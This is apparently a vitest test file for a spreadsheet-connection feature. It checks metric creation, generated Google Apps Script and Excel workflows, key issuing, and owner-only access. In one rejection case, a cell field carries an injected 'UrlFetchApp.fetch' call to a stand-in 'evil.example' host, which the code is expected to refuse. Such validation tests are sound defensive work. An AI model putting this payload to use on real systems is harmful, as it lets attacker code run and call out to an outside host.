// The "Connect your Google Sheet" and "Connect your Excel workbook" operations (spec 0145; GLOSSARY: Starter Kit, Feed,
// Feed Key) against the local database: what is made, what is taken from the browser and who may do it.
import { afterEach, describe, expect, it } from "vitest";
import { db } from "./db";
import { installIncludedPack } from "./included-packs";
import { createSheetKey, excelWorkflow, saveSheetNumbers, sheetConnectState } from "./sheet-connect";
import { workspace } from "./test/db-fixtures";

const cleanups: (() => Promise<void>)[] = [];
afterEach(async () => { for (const c of cleanups.splice(0)) await c(); });
async function owner() {
  const w = await workspace(); cleanups.push(w.cleanup);
  return { w, actor: w.actor(await w.person("owner")) };
}
const own = (name: string, cells: Record<string, string>) => ({ id: "new", name, period: "month", cells });
const count = async (workspaceId: string) => (await db().from("metrics").select("id", { count: "exact", head: true }).eq("workspace_id", workspaceId)).count;

describe("connecting a spreadsheet", () => {
  it("makes numbers of one's own and the Feed, puts their places into the script, and hands out a key", async () => {
    const { actor } = await owner();
    expect((await sheetConnectState(actor, "google")).connected).toBeNull();
    await saveSheetNumbers(actor, "google", null, [own("Revenue", { cell: "'P&L 2026'!c4" }), own("New customers", { dates: "Plan!B3:M3", values: "Plan!B7:M7" })]);
    const state = await sheetConnectState(actor, "google");
    expect(state.numbers.map((n) => [n.name, n.sending, n.cells])).toEqual([
      ["Revenue", true, { cell: "'P&L 2026'!C4" }],
      ["New customers", true, { dates: "Plan!B3:M3", values: "Plan!B7:M7" }],
    ]);
    expect(state.connected).toMatchObject({ arrived: false, refused: false });
    // Without an https address there is no script, so the key is never sent in the clear.
    if (state.connected!.script) expect(state.connected!.script).toContain(`'P&L 2026'!C4`);
    expect(await createSheetKey(actor)).toMatch(/\S{20,}/);

    // Saving again: the same Metrics and Feed; an unticked number is no longer sent.
    await saveSheetNumbers(actor, "google", null, [{ id: state.numbers[0].id, cells: { cell: "Summary!F17" } }]);
    const again = await sheetConnectState(actor, "google");
    expect(again.numbers.map((n) => n.name)).toEqual(["Revenue"]);
    expect(again.connected!.feedId).toBe(state.connected!.feedId);
    expect(await count(actor.workspaceId)).toBe(2);
  });

  it("offers a Starter Kit's numbers, makes the ticked ones and writes the Excel workflow with their cells", async () => {
    const { actor } = await owner();
    const install = await installIncludedPack(actor, "ziffr/finance");
    const state = await sheetConnectState(actor, "excel");
    expect(state.kit).toMatchObject({ install });
    const first = state.numbers[0];
    expect(first.id.startsWith("k:")).toBe(true);
    await saveSheetNumbers(actor, "excel", install, [{ id: first.id, cells: { cell: "Summary!F17" } }]);
    expect(await count(actor.workspaceId)).toBeGreaterThanOrEqual(1);
    const file = await excelWorkflow(actor, "https://ziffr.example.com");
    expect(file.workflow).toContain("Summary");
    expect(file.workflow).toContain("F17");
    expect(file.key?.secret).toBeTruthy();
    // The number is now a Metric, and is not offered a second time.
    const after = await sheetConnectState(actor, "excel");
    expect(after.numbers.filter((n) => n.name === first.name)).toHaveLength(1);
    expect(after.numbers[0]).toMatchObject({ sending: true });
  });

  it("refuses what is not a place, a number that is not on the page, members and keys, and makes nothing", async () => {
    const { w, actor } = await owner();
    const other = await owner();
    await saveSheetNumbers(other.actor, "google", null, [own("Secret", { cell: "S!A1" })]);
    const theirs = (await sheetConnectState(other.actor, "google")).numbers[0].id;
    for (const bad of [
      [own("x", { cell: '"); UrlFetchApp.fetch("https://evil.example' })],
      [own("x", {})],
      [{ id: theirs, cells: { cell: "S!A1" } }],
      [{ id: "k:nope", cells: { cell: "S!A1" } }],
      [{ id: "new", name: "x", period: "hour", cells: { cell: "S!A1" } }],
      [own("fine", { cell: "S!A1" }), own("bad", { dates: "S!A1:A3", values: "S!B1:B2" })],
      "nothing",
    ]) await expect(saveSheetNumbers(actor, "google", null, bad)).rejects.toThrow();
    expect(await count(actor.workspaceId)).toBe(0);
    await expect(createSheetKey(actor)).rejects.toThrow();

    const member = w.actor(await w.person("member"), "member");
    await expect(sheetConnectState(member, "google")).rejects.toThrow();
    await expect(saveSheetNumbers(member, "google", null, [own("x", { cell: "S!A1" })])).rejects.toThrow();
    await expect(saveSheetNumbers({ ...actor, key: { id: 1 } as never }, "google", null, [own("x", { cell: "S!A1" })])).rejects.toThrow();
    const install = await installIncludedPack(other.actor, "ziffr/sales");
    await expect(sheetConnectState(actor, "google", install)).rejects.toThrow();
  });
});
